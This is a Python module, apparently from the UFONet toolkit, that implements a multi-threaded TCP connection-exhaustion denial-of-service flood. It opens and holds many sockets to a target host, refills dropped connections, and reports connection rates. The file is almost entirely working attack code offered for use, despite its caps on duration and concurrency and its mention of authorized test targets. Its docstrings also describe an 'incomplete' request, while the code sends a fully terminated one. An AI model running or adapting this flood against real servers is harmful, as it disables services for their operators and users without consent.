#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Native TCP connection exhaustion module for UFONet.

The cheapest way to exhaust a server is not bandwidth, it is connection
slots.  This module opens TCP connections faster than the target can retire
them and then holds them open with a minimal, incomplete request so the
target keeps the worker and the file descriptor allocated.

Unlike the classic "starvation" attack this module needs neither root nor
an iptables rule: it only uses ordinary sockets, so it runs as a normal
user against an authorized test target.

This is a self-contained native implementation.  It has no external binary,
bridge, or framework dependency.

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

This file is part of UFONet and is distributed under the GNU General Public
License version 3 or later.
"""
from __future__ import annotations

import random
import socket
import threading
import time
from typing import List, Tuple

from core.mods._attack_common import (
    MAX_CONCURRENCY,
    MAX_DURATION,
    AttackStats,
    SocketRegistry,
    bounded_float,
    bounded_int,
    close_socket,
    effective_concurrency,
    format_rate,
    load_user_agents,
    parse_host_port,
    resolve_addresses,
    run_bounded_workers,
)


class TCPCONNECT(object):
    """TCP connection-slot exhaustion flood."""

    def __init__(
        self,
        concurrency: int = 32,
        timeout: float = 10.0,
        hold_seconds: float = 30.0,
        connections_per_worker: int = 4,
        allow_private: bool = False,
    ) -> None:
        self.connections_per_worker = bounded_int(
            connections_per_worker, "connections per worker", 1, 64
        )
        self.concurrency = effective_concurrency(
            bounded_int(concurrency, "concurrency", 1, MAX_CONCURRENCY),
            per_worker=self.connections_per_worker,
        )
        self.timeout = bounded_float(timeout, "timeout", 0.1, 60.0)
        self.hold_seconds = bounded_float(hold_seconds, "hold seconds", 0.1, 300.0)
        self.allow_private = bool(allow_private)
        self.user_agents = load_user_agents()

    def _partial_request(self, host: str) -> bytes:
        """Build an incomplete request so the target keeps the slot busy."""
        agent = self.user_agents[random.randrange(len(self.user_agents))]
        return (
            "GET /?cb=%08x HTTP/1.1\r\n"
            "Host: %s\r\n"
            "User-Agent: %s\r\n"
            "Connection: keep-alive\r\n"
            "\r\n"
            % (random.getrandbits(32), host, agent)
        ).encode("utf-8", "replace")

    def _worker(
        self,
        worker_id: int,
        stop_event: threading.Event,
        stats: AttackStats,
        address: Tuple[int, str],
        port: int,
        socket_registry: SocketRegistry,
    ) -> None:
        family, host = address
        held: List[socket.socket] = []
        try:
            while not stop_event.is_set():
                # Open a new connection while the worker still has room.
                if len(held) < self.connections_per_worker:
                    sock = None
                    try:
                        sock = socket.socket(family, socket.SOCK_STREAM)
                        sock.settimeout(self.timeout)
                        sock.connect((host, port))
                        socket_registry.register(sock)
                        held.append(sock)
                        stats.increment("connections")
                        try:
                            sock.sendall(self._partial_request(host))
                            stats.increment("requests")
                        except OSError:
                            stats.increment("errors")
                    except Exception:
                        stats.increment("errors")
                        if sock is not None:
                            socket_registry.unregister(sock)
                            close_socket(sock)
                        stop_event.wait(0.05)
                    continue

                # Every slot is taken: wait for one of them to go away and
                # replace it, so the target keeps its connection slots busy.
                time.sleep(min(0.5, self.hold_seconds))
                for sock in list(held):
                    if stop_event.is_set():
                        break
                    try:
                        sock.settimeout(0.2)
                        if not sock.recv(1):
                            held.remove(sock)
                            socket_registry.unregister(sock)
                            close_socket(sock)
                    except socket.timeout:
                        continue
                    except OSError:
                        if sock in held:
                            held.remove(sock)
                        socket_registry.unregister(sock)
                        close_socket(sock)
        finally:
            for sock in held:
                socket_registry.unregister(sock)
                close_socket(sock)

    def attacking(self, target: str, duration: int) -> bool:
        """Run the connection exhaustion flood for a bounded number of seconds."""
        run_seconds = bounded_int(duration, "duration", 1, MAX_DURATION)
        host, port = parse_host_port(target, 80)
        addresses = resolve_addresses(
            host,
            port,
            allow_private=self.allow_private,
        )
        chosen = random.choice(addresses)

        print(
            "[Info] [AI] [TCPCONNECT] Ready: %s:%d (%ds, %d workers)"
            % (host, port, run_seconds, self.concurrency)
        )

        socket_registry = SocketRegistry()

        def worker(
            worker_id: int,
            stop_event: threading.Event,
            stats: AttackStats,
        ) -> None:
            self._worker(
                worker_id,
                stop_event,
                stats,
                chosen,
                port,
                socket_registry,
            )

        stats, elapsed = run_bounded_workers(
            worker,
            self.concurrency,
            run_seconds,
            name="UFONet-TCPCONNECT",
            socket_registry=socket_registry,
        )
        snapshot = stats.snapshot()
        connections = snapshot.get("connections", 0)
        print(
            "[Info] [AI] [TCPCONNECT] Complete: connections=%d requests=%d "
            "errors=%d rate=%.0f conn/s"
            % (
                connections,
                snapshot.get("requests", 0),
                snapshot.get("errors", 0),
                format_rate(connections, elapsed),
            )
        )
        return True


__all__ = ["TCPCONNECT"]
